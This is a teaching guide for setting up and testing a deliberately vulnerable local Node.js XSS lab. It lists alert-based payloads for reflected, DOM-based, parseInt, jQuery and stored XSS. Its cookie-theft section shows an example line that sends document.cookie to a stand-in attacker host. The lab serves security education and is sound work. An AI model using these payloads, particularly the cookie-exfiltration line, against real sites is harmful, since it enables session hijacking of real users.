# XSS Lab Setup and Testing Instructions

This document provides instructions on setting up, running, and testing the XSS vulnerability demonstration server. The goal is to understand different types of XSS vulnerabilities and how they can be exploited.

## Prerequisites

You'll need to have **Node.js** and **npm** (Node Package Manager) installed on your system. You can download them from [https://nodejs.org/](https://nodejs.org/).

The server requires these Node.js dependencies:
- `express`: Web server framework
- `morgan`: HTTP request logger middleware
- `body-parser`: Middleware for parsing request bodies

## Installation Steps

1.  **Create a Project Directory:**
    Open your terminal or command prompt and run:
    ```bash
    mkdir xss-lab
    cd xss-lab
    ```

2.  **Initialize Node.js Project:**
    This creates a `package.json` file to manage dependencies.
    ```bash
    npm init -y
    ```

3.  **Install Dependencies:**
    Install the required npm packages.
    ```bash
    npm install express morgan body-parser
    ```

4.  **Create the Server File:**
    Create a file named `server.js` in the `xss-lab` directory and paste the entire provided `server.js` code into this file.

5.  **Create Necessary Directories:**
    The server needs a `public` directory (though not used extensively in this example) and a `logs` directory for file logging.
    ```bash
    mkdir public
    mkdir logs
    ```

## Running the Server

1.  **Start the Server:**
    Navigate to the `xss-lab` directory in your terminal and run:
    ```bash
    node server.js
    ```

2.  **Access the Lab:**
    Open your web browser and go to: `http://localhost:3000`
    You should see the main index page listing the different XSS demos.

## Testing Payloads for Each Vulnerability

Here are specific payloads designed to trigger alerts on each vulnerable endpoint. Test these by entering them into the input fields or manipulating the URL directly. Observe the browser behavior and the server logs in your terminal.

---

### 1. Reflected XSS (`/reflect`)

**Vulnerability:** The `name` query parameter is directly inserted into the HTML response without sanitization.

**Test Payloads:**

*   **Basic Alert:** Append this to the URL: `?name=<script>alert('Reflected XSS!')</script>`
    *   *Full URL:* `http://localhost:3000/reflect?name=<script>alert('Reflected XSS!')</script>`
*   **Image Error Alert:** Append this to the URL: `?name=<img src=x onerror=alert('Reflected Image XSS!')>`
    *   *Full URL:* `http://localhost:3000/reflect?name=<img src=x onerror=alert('Reflected Image XSS!')>`
*   **Cookie Alert (if logged in):** First, log in via `/login`, then visit:
    *   *Full URL:* `http://localhost:3000/reflect?name=<script>alert('Cookie: '+document.cookie)</script>`

---

### 2. DOM-Based XSS (`/dom`)

**Vulnerability:** The `input` query parameter is processed by client-side JavaScript. The `escapeHtml` function attempts to remove `<script>` tags, but it's imperfect and doesn't sanitize against other vectors like event handlers. The manipulation happens directly in the browser's DOM.

**Test Payloads:**

*   **Image Error Alert (Bypasses `<script>` filter):** Append this to the URL: `?input=<img src=x onerror=alert('DOM XSS!')>`
    *   *Full URL:* `http://localhost:3000/dom?input=<img src=x onerror=alert('DOM XSS!')>`
*   **SVG Load Alert (Alternative bypass):** Append this to the URL: `?input=<svg onload=alert('DOM SVG XSS!')>`
    *   *Full URL:* `http://localhost:3000/dom?input=<svg onload=alert('DOM SVG XSS!')>`

---

### 3. ParseInt Vulnerability (`/parseint`)

**Vulnerability:** `parseInt()` extracts only the leading integer from the `id` query parameter for `slotId`, but the *original, unsanitized* `userdata` string is passed to `fillSlot()` and inserted into the page using `innerHTML`. The `fillSlot` function *also* explicitly finds and executes any injected `<script>` tags.

**Test Payloads:**

*   **Basic Script Alert:** Append this to the URL: `?id=1<script>alert('ParseInt XSS!')</script>`
    *   *Full URL:* `http://localhost:3000/parseint?id=1<script>alert('ParseInt XSS!')</script>`
    *   *Explanation:* `parseInt` gets `1`, but `fillSlot` inserts the full string including the script, which then gets executed.
*   **Image Error Alert:** Append this to the URL: `?id=1<img src=x onerror=alert('ParseInt Image XSS!')>`
    *   *Full URL:* `http://localhost:3000/parseint?id=1<img src=x onerror=alert('ParseInt Image XSS!')>`

---

### 4. jQuery Vulnerability (`/jquery`)

**Vulnerability:** The `error` query parameter is directly inserted into the DOM using jQuery's `.html()` method, which interprets the input as HTML, allowing script execution.

**Test Payloads:**

*   **Basic Script Alert:** Append this to the URL: `?error=<script>alert('jQuery XSS!')</script>`
    *   *Full URL:* `http://localhost:3000/jquery?error=<script>alert('jQuery XSS!')</script>`
*   **Image Error Alert:** Append this to the URL: `?error=<img src=x onerror=alert('jQuery Image XSS!')>`
    *   *Full URL:* `http://localhost:3000/jquery?error=<img src=x onerror=alert('jQuery Image XSS!')>`
*   **Cookie Alert (if logged in):** First, log in via `/login`, then visit:
    *   *Full URL:* `http://localhost:3000/jquery?error=<img src=x onerror=alert('Cookie: '+document.cookie)>`

---

### 5. Stored XSS (`/stored`)

**Vulnerability:** Messages posted via the form (`/post-message`) are stored in the server's memory (in the `messages` array) without sanitization. When the `/stored` page is loaded, these messages are rendered directly into the HTML for *all* users.

**Test Steps:**

1.  Go to `http://localhost:3000/stored`.
2.  In the "Post a Message" textarea, enter one of the following payloads:
    *   `<script>alert('Stored XSS!')</script>`
    *   `<img src="x" onerror="alert('Stored Image XSS!')">`
    *   `(After logging in) <script>alert('Stored Cookie XSS: ' + document.cookie)</script>`
3.  Click "Post Message".
4.  You will be redirected back to `/stored`. The script you posted should now execute.
5.  Reload the `/stored` page. The script will execute again because it's persistently stored (in server memory for this demo).

---

### 6. Cookie Stealing (via other XSS points)

**Vulnerability:** The session cookie (`user=admin`) set during login (`/process-login`) has `httpOnly: false`. This means it's accessible via JavaScript (`document.cookie`), making it stealable if an XSS vulnerability exists elsewhere.

**Test Steps:**

1.  Go to `http://localhost:3000/login` and log in using `admin` / `password`. You will be redirected to `/profile` and the cookie will be set.
2.  Now, exploit any of the previous XSS vulnerabilities (Reflected, ParseInt, jQuery, Stored) using a payload that accesses `document.cookie`.
    *   *Example using Reflected:* Visit `http://localhost:3000/reflect?name=<script>alert(document.cookie)</script>`
    *   *Example using Stored:* Post `<script>alert(document.cookie)</script>` on the `/stored` page.
3.  The alert box should display the `user=admin` cookie (and potentially others).
    *   *Note:* A real attacker wouldn't use `alert`. They would use `fetch` or `<img>` tags to send the cookie to their own server, e.g., `<script>fetch('http://attacker.com/log?cookie='+document.cookie)</script>`.

---

## Viewing the Logs

1.  **Console Logs:** Watch the terminal where you ran `node server.js`. Each request will be logged with details like IP, method, URL, headers, query parameters, and body (for POST requests). This helps visualize the attacker's input reaching the server.
2.  **File Logs:** Check the `logs/access.log` file inside the `xss-lab` directory. This file contains combined format logs for every request, providing a persistent record.

## Teaching Approach

1.  Explain each XSS type (Reflected, Stored, DOM-based) conceptually.
2.  Demonstrate each vulnerability endpoint one by one using the specific payloads above.
3.  Show how the user input is reflected/stored/processed unsafely by inspecting the server code (`server.js`) and the browser's developer tools (View Source, Inspect Element).
4.  Emphasize how the server logs capture the malicious payloads, showing what information might be exposed to operators or logging systems.
5.  Discuss the `httpOnly` flag for cookies and demonstrate how its absence enables cookie theft via XSS.
6.  Briefly touch upon mitigation techniques (input sanitization, output encoding, Content Security Policy) after demonstrating the vulnerabilities.

## Important Notes

*   **Educational Use Only:** This server is **intentionally vulnerable**. Do NOT deploy it publicly. Use it only in isolated, controlled environments for learning purposes.
*   **No Real Security:** The server implements minimal to no security protections to make the vulnerabilities obvious.
*   **Log Contents:** Be aware that the logs capture potentially sensitive data sent in requests, including any simulated malicious payloads.

## Cleaning Up

1.  **Stop the Server:** Press `Ctrl + C` in the terminal where the server is running.
2.  **Review Logs:** Examine the `logs/access.log` file to see the history of requests made during the testing session.
3.  **(Optional) Delete Logs/Directory:** You can delete the `logs` directory or the entire `xss-lab` project directory when finished.